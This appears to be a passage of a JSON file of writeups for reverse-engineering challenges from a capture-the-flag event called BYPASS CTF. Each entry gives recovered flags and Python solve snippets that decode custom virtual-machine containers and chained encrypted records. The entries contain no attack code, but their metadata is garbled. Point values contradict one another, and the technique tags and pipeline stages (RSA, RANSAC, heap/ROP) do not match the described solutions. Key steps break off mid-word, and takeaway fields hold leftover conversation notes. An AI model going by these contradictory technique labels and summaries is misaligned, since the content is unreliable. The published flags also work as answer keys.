    "codeSnippet": "import struct, hashlib, zlib, json\n\nwith open(\"/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/clockwork_requiem/Clockwork_Requiem.cvm\", \"rb\") as f:\n    _data = f.read()\n\n_pos = 4\nCHUNKS = {}\nwhile _pos + 8 <= len(_data):\n    _tag = _data[_pos:_pos+4].decode()\n    _ln = struct.unpack(\">I\", _data[_pos+4:_pos+8])[0]\n    CHUNKS[_tag] = _data[_pos+8:_pos+8+_ln]\n    _pos += 8 + _ln\n\n_arcv = CHUNKS[\"ARCV\"]\nRECS = []\n_p = 0\nwhile _p < len(_arcv):\n    _ln = struct.unpack(\">I\", _arcv[_p:_p+4])[0]\n    RECS.append(_arcv[_p+4:_p+4+_ln])\n    _p += 4 + _ln\n\nINIT = \"DISPATCH-9927B37413FDF6BD03939E75862524944384AA9E80D74667\"\n\ndef open_rec_raw(seq, prev_str):\n    ct = RECS[seq - 1]\n    seed = b\"CR\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, ks))\n    return zlib.decompress(pt)\n\ndef open_rec(seq, prev_str):\n    raw = open_rec_raw(seq, prev_str)\n    if raw[:4] != b\"CVM4\":\n        return [(\"RAW\", raw)]\n    tp = 4\n    items = []\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation, so formatting follows the inline specification in the request. 4. Workspace copy of challenge binary: After a server restart, `clockwork_requiem/Clockwork_Requiem.cvm` is no longer present in the workspace root (the original upload was accessed from the conversation `.user_uploaded/` directory, and the full solver scripts remain in the conversation scratch directory). 5. Truncated console outputs for Records 1–41: Some intermediate ",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Clockwork Requiem"
      }
    ],
    "markdown": "# Clockwork Requiem\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resources:\n\n## Triage & Recon\nAnalyzed provided Reverse Engineering artifacts.\n\n## Core Approach\n> > File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the workspace root and was left untouched. This file is saved separately in the conversation artifact directory.\n\n## Key Steps\n1. BYPASS CTF 2026 — Solution Recovery and Technical Writeup: > > File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the workspace root and was left unt\n2. 1. Clockwork Requiem: Points: 250 Author: `jasuskixd`\n3. Challenge Description: > A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Prov\n4. Solution: #### Challenge Overview `Clockwork_Requiem.cvm` is a custom `CVM3` binary container holding a reversible 80-cell byte virtual machine (`HEAD`, `ASMB`, `TRCE`, `PROG`, `TE\n5. C. Missing Information: 1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2. Refer\n\n## Solve Script / Commands\n```python\nimport struct, hashlib, zlib, json\n\nwith open(\"/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/clockwork_requiem/Clockwork_Requiem.cvm\", \"rb\") as f:\n    _data = f.read()\n\n_pos = 4\nCHUNKS = {}\nwhile _pos + 8 <= len(_data):\n    _tag = _data[_pos:_pos+4].decode()\n    _ln = struct.unpack(\">I\", _data[_pos+4:_pos+8])[0]\n    CHUNKS[_tag] = _data[_pos+8:_pos+8+_ln]\n    _pos += 8 + _ln\n\n_arcv = CHUNKS[\"ARCV\"]\nRECS = []\n_p = 0\nwhile _p < len(_arcv):\n    _ln = struct.unpack(\">I\", _arcv[_p:_p+4])[0]\n    RECS.append(_arcv[_p+4:_p+4+_ln])\n    _p += 4 + _ln\n\nINIT = \"DISPATCH-9927B37413FDF6BD03939E75862524944384AA9E80D74667\"\n\ndef open_rec_raw(seq, prev_str):\n    ct = RECS[seq - 1]\n    seed = b\"CR\" + struct.pack(\">I\", seq) + prev_str.encode(\"utf-8\")\n    ks = hashlib.shake_256(seed).digest(len(ct))\n    pt = bytes(a ^ b for a, b in zip(ct, ks))\n    return zlib.decompress(pt)\n\ndef open_rec(seq, prev_str):\n    raw = open_rec_raw(seq, prev_str)\n    if raw[:4] != b\"CVM4\":\n        return [(\"RAW\", raw)]\n    tp = 4\n    items = []\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{clockwork_requiem_f38c7f1ac5e4b2e2c79f95b27d2120c6}\n```\n\n## Takeaway\n1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation, so formatting follows the inline specification in the request. 4. Workspace copy of challenge binary: After a server restart, `clockwork_requiem/Clockwork_Requiem.cvm` is no longer present in the workspace root (the original upload was accessed from the conversation `.user_uploaded/` directory, and the full solver scripts remain in the conversation scratch directory). 5. Truncated console outputs for Records 1–41: Some intermediate \n"
  },
  {
    "id": "reverse-engineering-hollow-automation",
    "slug": "hollow-automation",
    "title": "Hollow Automation",
    "category": "Reverse Engineering",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}",
    "techniques": [
      "Lattice / LLL",
      "GF(2) / Linear Algebra",
      "RANSAC",
      "DSP / Audio"
    ],
    "summary": "Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engi",
    "objective": "Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engineering / custom VM / chained archive - Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,652,222` bytes - SHA-256: `e5a325ed1089b3e9e2927204c48e75c6ab91757819d1a756479a1d3731184ecd` - Reverse-engineering handoff document summarizing prior progress through record 20 and partial record 21.",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "#### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial state contains a CRC32-protected dispatch string. 2. A 55-record chained archive (`ARCI` manifest and `ARCV` ciphertext stream). Records 1–54 each decrypt to a `zlib`-compressed multi-TLV `CVM4` bundle containing two `SPEC`/`DATA` puzzle pairs; record 55 decrypts directly to the UTF-8 flag. The key for record $n$ (1-based) is generated from `SHAKE-256(\"HA\"  previous_utf8)`, where `previous` is the recovered dispatch string for record 1 and the canonical answer of record $n-1$ (its two puzzle answers joined by a single LF) for",
    "keySteps": [
      "Challenge Description: Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Re",
      "Solution: #### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial s",
      "Key derivation & record unwrapping from ha/chain.py: def unwrap_record(seq, previous, arcv_list=None): if arcv_list is None: arcv_list = parse_arcv(parse_sections()[\"ARCV\"]) ct = arcv_list[seq - 1] h_in = b\"HA\" + struct.pac",
      "ARCV count: 55: text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`"
    ],
    "codeSnippet": "# Key derivation & record unwrapping from ha/chain.py\ndef unwrap_record(seq, previous, arcv_list=None):\n    if arcv_list is None:\n        arcv_list = parse_arcv(parse_sections()[\"ARCV\"])\n    ct = arcv_list[seq - 1]\n    h_in = b\"HA\" + struct.pack(\">I\", seq) + previous.encode(\"utf-8\")\n    ks = hashlib.shake_256(h_in).digest(len(ct))\n    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))\n    raw = zlib.decompress(pt_comp)\n    items = parse_cvm4(raw)\n    return items",
    "takeaway": "text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Hollow Automation"
      }
    ],
    "markdown": "# Hollow Automation\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, RANSAC, DSP / Audio\n\n## Objective\nOriginal platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engineering / custom VM / chained archive - Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,652,222` bytes - SHA-256: `e5a325ed1089b3e9e2927204c48e75c6ab91757819d1a756479a1d3731184ecd` - Reverse-engineering handoff document summarizing prior progress through record 20 and partial record 21.\n\n## Triage & Recon\nAnalyzed provided Reverse Engineering artifacts.\n\n## Core Approach\n#### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial state contains a CRC32-protected dispatch string. 2. A 55-record chained archive (`ARCI` manifest and `ARCV` ciphertext stream). Records 1–54 each decrypt to a `zlib`-compressed multi-TLV `CVM4` bundle containing two `SPEC`/`DATA` puzzle pairs; record 55 decrypts directly to the UTF-8 flag. The key for record $n$ (1-based) is generated from `SHAKE-256(\"HA\"  previous_utf8)`, where `previous` is the recovered dispatch string for record 1 and the canonical answer of record $n-1$ (its two puzzle answers joined by a single LF) for\n\n## Key Steps\n1. Challenge Description: Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Re\n2. Solution: #### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial s\n3. Key derivation & record unwrapping from ha/chain.py: def unwrap_record(seq, previous, arcv_list=None): if arcv_list is None: arcv_list = parse_arcv(parse_sections()[\"ARCV\"]) ct = arcv_list[seq - 1] h_in = b\"HA\" + struct.pac\n4. ARCV count: 55: text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`\n\n## Solve Script / Commands\n```python\n# Key derivation & record unwrapping from ha/chain.py\ndef unwrap_record(seq, previous, arcv_list=None):\n    if arcv_list is None:\n        arcv_list = parse_arcv(parse_sections()[\"ARCV\"])\n    ct = arcv_list[seq - 1]\n    h_in = b\"HA\" + struct.pack(\">I\", seq) + previous.encode(\"utf-8\")\n    ks = hashlib.shake_256(h_in).digest(len(ct))\n    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))\n    raw = zlib.decompress(pt_comp)\n    items = parse_cvm4(raw)\n    return items\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}\n```\n\n## Takeaway\ntext === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`\n"
  },
  {
    "id": "reverse-engineering-jackson-gatekeeper",
    "slug": "jackson-gatekeeper",
    "title": "Jackson Gatekeeper",
    "category": "Reverse Engineering",
    "points": 100,
    "difficulty": "easy",
    "flag": "BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}",
    "techniques": [
      "RSA",
      "GF(2) / Linear Algebra",
      "RANSAC",
      "Heap / ROP Pwn"
    ],
    "summary": "> The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instruction",
    "objective": "> The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instructions. Tommy believes the device stored more than the usual entry and exit records; restoring its intended program behavior may reveal what it remembered. > > Flag format: BYPASS_CTF{...} Metadata: 100 points, Author: `jasuskixd`. Provided Resources: - Size: `223,083` bytes - SHA-256: `3fb12de83dc32dc2c4e8b365288de2172f8d942a3291f33219722003d68baeaa`",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "#### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modules / 20 programs, where each module has its own unknown permutation of 16 opcodes (`PUSH`, `LOAD`, `SAVE`, `ADD`, `SUB`, `XOR`, `AND`, `OR`, `ROT`, `DUP`, `SWAP`, `DROP`, `MUL`, `NEG`, `SELECT`, `JNZ`). 2. A 21-page encrypted notebook (`notebook.pages`). Pages 1–20 are single-puzzle JSON payloads verified by per-page SHA-256; page 21 is the literal flag. #### Tools Used - `python3` (standard library: `base64`, `hashlib`, `hmac`, `json`, `struct`, `zlib`, `itertools`, `collections`, `random`) - Python packages: `numpy` - `gcc",
    "keySteps": [
      "Challenge Description: > The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar i",
      "Solution: #### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modul",
      "Key derivation & page decryption from jg/chain.py: def unwrap_page(doc, num, prev_answer): salt = bytes.fromhex(doc[\"notebook\"][\"salt\"]) page = doc[\"notebook\"][\"pages\"][num - 1] ct = base64.b64decode(page[\"body\"]) key = h",
      "VM SOLVED! 20 programs, token=36a03859e1ba77603d20912c10459768954a942d8751f89c2588959d49616e21: text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag: `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`"
    ],
    "codeSnippet": "# Key derivation & page decryption from jg/chain.py\ndef unwrap_page(doc, num, prev_answer):\n    salt = bytes.fromhex(doc[\"notebook\"][\"salt\"])\n    page = doc[\"notebook\"][\"pages\"][num - 1]\n    ct = base64.b64decode(page[\"body\"])\n    key = hashlib.sha256(prev_answer.encode(\"utf-8\") + salt).digest()\n    ks = bytearray()\n    ctr = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack(\">HI\", num, ctr), hashlib.sha256).digest())\n        ctr += 1\n    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks[: len(ct)])))\n    assert hashlib.sha256(pt).hexdigest() == page[\"sha256\"]\n    return pt.decode(\"utf-8\")",
    "takeaway": "text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag: `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "RSA",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "GF(2) / Linear Algebra",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Jackson Gatekeeper"
      }
    ],
    "markdown": "# Jackson Gatekeeper\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 100\n- **Difficulty:** Easy\n- **Techniques:** RSA, GF(2) / Linear Algebra, RANSAC, Heap / ROP Pwn\n\n## Objective\n> The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instructions. Tommy believes the device stored more than the usual entry and exit records; restoring its intended program behavior may reveal what it remembered. > > Flag format: BYPASS_CTF{...} Metadata: 100 points, Author: `jasuskixd`. Provided Resources: - Size: `223,083` bytes - SHA-256: `3fb12de83dc32dc2c4e8b365288de2172f8d942a3291f33219722003d68baeaa`\n\n## Triage & Recon\nAnalyzed provided Reverse Engineering artifacts.\n\n## Core Approach\n#### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modules / 20 programs, where each module has its own unknown permutation of 16 opcodes (`PUSH`, `LOAD`, `SAVE`, `ADD`, `SUB`, `XOR`, `AND`, `OR`, `ROT`, `DUP`, `SWAP`, `DROP`, `MUL`, `NEG`, `SELECT`, `JNZ`). 2. A 21-page encrypted notebook (`notebook.pages`). Pages 1–20 are single-puzzle JSON payloads verified by per-page SHA-256; page 21 is the literal flag. #### Tools Used - `python3` (standard library: `base64`, `hashlib`, `hmac`, `json`, `struct`, `zlib`, `itertools`, `collections`, `random`) - Python packages: `numpy` - `gcc\n\n## Key Steps\n1. Challenge Description: > The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar i\n2. Solution: #### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modul\n3. Key derivation & page decryption from jg/chain.py: def unwrap_page(doc, num, prev_answer): salt = bytes.fromhex(doc[\"notebook\"][\"salt\"]) page = doc[\"notebook\"][\"pages\"][num - 1] ct = base64.b64decode(page[\"body\"]) key = h\n4. VM SOLVED! 20 programs, token=36a03859e1ba77603d20912c10459768954a942d8751f89c2588959d49616e21: text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag: `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`\n\n## Solve Script / Commands\n```python\n# Key derivation & page decryption from jg/chain.py\ndef unwrap_page(doc, num, prev_answer):\n    salt = bytes.fromhex(doc[\"notebook\"][\"salt\"])\n    page = doc[\"notebook\"][\"pages\"][num - 1]\n    ct = base64.b64decode(page[\"body\"])\n    key = hashlib.sha256(prev_answer.encode(\"utf-8\") + salt).digest()\n    ks = bytearray()\n    ctr = 0\n    while len(ks) < len(ct):\n        ks.extend(hmac.new(key, struct.pack(\">HI\", num, ctr), hashlib.sha256).digest())\n        ctr += 1\n    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks[: len(ct)])))\n    assert hashlib.sha256(pt).hexdigest() == page[\"sha256\"]\n    return pt.decode(\"utf-8\")\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}\n```\n\n## Takeaway\ntext === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag: `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`\n"
  },
  {
    "id": "reverse-engineering-pittsburgh-checkpoint",
    "slug": "pittsburgh-checkpoint",
    "title": "Pittsburgh Checkpoint",
    "category": "Reverse Engineering",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{7h3_8r0k3n_9473_r3m3m83r5}",
    "techniques": [
      "Lattice / LLL",
      "RSA",
      "GF(2) / Linear Algebra",
      "Reed-Solomon / ECC"
    ],
    "summary": "> Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and",
    "objective": "> Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and several recorded program states. The controller seems to have been used for something beyond ordinary checkpoint operations. Its final output may still be recoverable if the behavior of the machine can be reconstructed from the surviving records. > > Flag format: BYPASS_CTF{...} Provided Resources: - `Pittsburgh_Checkpoint.cvm` (522,128 bytes; uploaded as `media_1798380722508_f25e2b7b.cvm`)",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "#### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzles: 1. Layer 1 (`CVM9`): Nine independent 16-bit register VM modules, each with permuted physical registers and opcodes. Recovering each module's register and opcode mappings, executing all 27 embedded programs, and hashing their terminal states derives a key to decrypt an embedded `CVM3` image. 2. Layer 2 (`CVM3`): An 80-byte-cell reversible VM with obfuscated 3-byte instructions (`ASMB`), execution traces with an unknown export permutation and XOR mask (`TRCE`), and a 6,500-instruction program (`PROG`) culminating in `TERM",
    "keySteps": [
      "1. Pittsburgh Checkpoint: Points: 150 Author: jasuskixd",
      "Challenge Description: > Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic ",
      "Solution: #### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzl",
      "C. Missing Information: 1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the "
    ],
    "codeSnippet": "import hashlib\nimport hmac\nimport json\nimport os\nimport struct\nimport zlib\n\nMASK = 0xFFFF\n\nOPS = [\n    \"MOV\", \"ADD\", \"SUB\", \"XOR\", \"AND\", \"OR\", \"ROL\", \"MUL\",\n    \"LOADI\", \"LOAD\", \"STORE\", \"SWAP\", \"JNZ\", \"CMPLT\", \"ADC\", \"NOT\",\n]\n\n\ndef rol16(val, shift):\n    s = shift % 16\n    return ((val << s) | (val >> (16 - s))) & MASK\n\n\ndef exec_op(op, regs, mem, pc, a, b, c, imm):\n    regs = list(regs)\n    mem = list(mem)\n    next_pc = pc + 1\n    if op == \"MOV\":\n        regs[a] = regs[b]\n    elif op == \"ADD\":\n        regs[a] = (regs[b] + regs[c]) & MASK\n    elif op == \"SUB\":\n        regs[a] = (regs[b] - regs[c]) & MASK\n    elif op == \"XOR\":\n        regs[a] = regs[b] ^ regs[c]\n    elif op == \"AND\":\n        regs[a] = regs[b] & regs[c]\n    elif op == \"OR\":\n        regs[a] = regs[b] | regs[c]\n# ... (truncated for brevity; see full script in repo)",
    "takeaway": "1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the platform's category label (classified above as Reverse Engineering / Custom VM by inference). 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but not attached to this conversation, so formatting followed the explicit structure in the prompt. 5. Truncated Full Answers for Entries 1, 3, 7, 10, and 14: The full serialized canonical answers for a few long records (e.g., Entry 1 Record 0 parse tree, Entry 3 Record 1 16-chunk string, Entry 7 Record 0 tone-pair list and Record 1 32-value",
    "pipeline": [
      {
        "label": "Artifact Triage",
        "detail": "Inspect Reverse Engineering inputs"
      },
      {
        "label": "Lattice / LLL",
        "detail": "Identify core weakness / signal"
      },
      {
        "label": "RSA",
        "detail": "Extract & decode payload"
      },
      {
        "label": "Flag Recovery",
        "detail": "Verify Pittsburgh Checkpoint"
      }
    ],
    "markdown": "# Pittsburgh Checkpoint\n\n- **Team:** NotSoSad\n- **Category:** Reverse Engineering\n- **Points:** 150\n- **Difficulty:** Hard\n- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC\n\n## Objective\n> Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic traces and several recorded program states. The controller seems to have been used for something beyond ordinary checkpoint operations. Its final output may still be recoverable if the behavior of the machine can be reconstructed from the surviving records. > > Flag format: BYPASS_CTF{...} Provided Resources: - `Pittsburgh_Checkpoint.cvm` (522,128 bytes; uploaded as `media_1798380722508_f25e2b7b.cvm`)\n\n## Triage & Recon\nAnalyzed provided Reverse Engineering artifacts.\n\n## Core Approach\n#### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzles: 1. Layer 1 (`CVM9`): Nine independent 16-bit register VM modules, each with permuted physical registers and opcodes. Recovering each module's register and opcode mappings, executing all 27 embedded programs, and hashing their terminal states derives a key to decrypt an embedded `CVM3` image. 2. Layer 2 (`CVM3`): An 80-byte-cell reversible VM with obfuscated 3-byte instructions (`ASMB`), execution traces with an unknown export permutation and XOR mask (`TRCE`), and a 6,500-instruction program (`PROG`) culminating in `TERM\n\n## Key Steps\n1. 1. Pittsburgh Checkpoint: Points: 150 Author: jasuskixd\n2. Challenge Description: > Inside a deserted Pittsburgh checkpoint, an old FEDRA controller survived long after its operators disappeared. Its memory contains unfamiliar instructions, diagnostic \n3. Solution: #### Challenge Overview `Pittsburgh_Checkpoint.cvm` is a multi-stage container wrapping three nested layers of custom virtual machines and cryptographic/algorithmic puzzl\n4. C. Missing Information: 1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the \n\n## Solve Script / Commands\n```python\nimport hashlib\nimport hmac\nimport json\nimport os\nimport struct\nimport zlib\n\nMASK = 0xFFFF\n\nOPS = [\n    \"MOV\", \"ADD\", \"SUB\", \"XOR\", \"AND\", \"OR\", \"ROL\", \"MUL\",\n    \"LOADI\", \"LOAD\", \"STORE\", \"SWAP\", \"JNZ\", \"CMPLT\", \"ADC\", \"NOT\",\n]\n\n\ndef rol16(val, shift):\n    s = shift % 16\n    return ((val << s) | (val >> (16 - s))) & MASK\n\n\ndef exec_op(op, regs, mem, pc, a, b, c, imm):\n    regs = list(regs)\n    mem = list(mem)\n    next_pc = pc + 1\n    if op == \"MOV\":\n        regs[a] = regs[b]\n    elif op == \"ADD\":\n        regs[a] = (regs[b] + regs[c]) & MASK\n    elif op == \"SUB\":\n        regs[a] = (regs[b] - regs[c]) & MASK\n    elif op == \"XOR\":\n        regs[a] = regs[b] ^ regs[c]\n    elif op == \"AND\":\n        regs[a] = regs[b] & regs[c]\n    elif op == \"OR\":\n        regs[a] = regs[b] | regs[c]\n# ... (truncated for brevity; see full script in repo)\n```\n\n## Verified Flag\n```text\nBYPASS_CTF{7h3_8r0k3n_9473_r3m3m83r5}\n```\n\n## Takeaway\n1. Official Challenge Category: The challenge prompt provided the title (`Pittsburgh Checkpoint`), point value (`150`), and author (`jasuskixd`), but did not specify the platform's category label (classified above as Reverse Engineering / Custom VM by inference). 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was referenced in the request but not attached to this conversation, so formatting followed the explicit structure in the prompt. 5. Truncated Full Answers for Entries 1, 3, 7, 10, and 14: The full serialized canonical answers for a few long records (e.g., Entry 1 Record 0 parse tree, Entry 3 Record 1 16-chunk string, Entry 7 Record 0 tone-pair list and Record 1 32-value\n"
  },
  {
    "id": "reverse-engineering-the-machine-that-never-ran",
    "slug": "the-machine-that-never-ran",
    "title": "The Machine That Never Ran",
    "category": "Reverse Engineering",
    "points": 150,
    "difficulty": "hard",
    "flag": "BYPASS_CTF{the_machine_that_never_ran_remembers_who_moved_first}",
    "techniques": [
      "RSA",
      "LSB / Stego",
      "ELF / Binary RE",
      "Heap / ROP Pwn"
    ],
    "summary": "> A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but so",
    "objective": "> A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gone — but someone rebuilt it in software. > > The attached program is the machine. Run it: it shows a tray that was set up and never wound, and asks for the tray after the spring is wound and allowed to run down. Feed it the correct resting tray and it prints the flag. > > Figure out how the machine steps. > > Flag format: BYPASS_CTF{...} Provided Resources: - `the-machine` (ELF 64-bit LSB executable, x86-64, statically linked, stripped, 26,712 bytes)",
    "triage": "Analyzed provided Reverse Engineering artifacts.",
    "approach": "#### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes cell `(2, 0)` on its left face (`d = 3`), propagating pulses through connected gear ports and rotating each visited gear. After 7 turns, the user must supply the final 5×6 orientation grid (digits `0`–`3` and `.` for empty cells) to receive the flag. #### Tools Used - `ls`, `file` — file inspection - `readelf` — ELF section headers and entry point lookup - `strings` — quick extraction of embedded text and grid layout strings - `objdump` (Intel syntax) — disassembly of `main` and the recursive step function, and `.rodata` hex ",
    "keySteps": [
      "Challenge Description: > A crate of papers came with a mechanical computer: a 5×6 bed of interchangeable geared parts, driven by a single plunger and a wind-up spring. The machine itself is gon",
      "Solution: #### Challenge Overview The provided binary simulates a 5×6 grid of rotating mechanical gears (`B`, `L`, `F`, `X`, and empty `.` cells). On each turn, a plunger strikes c",
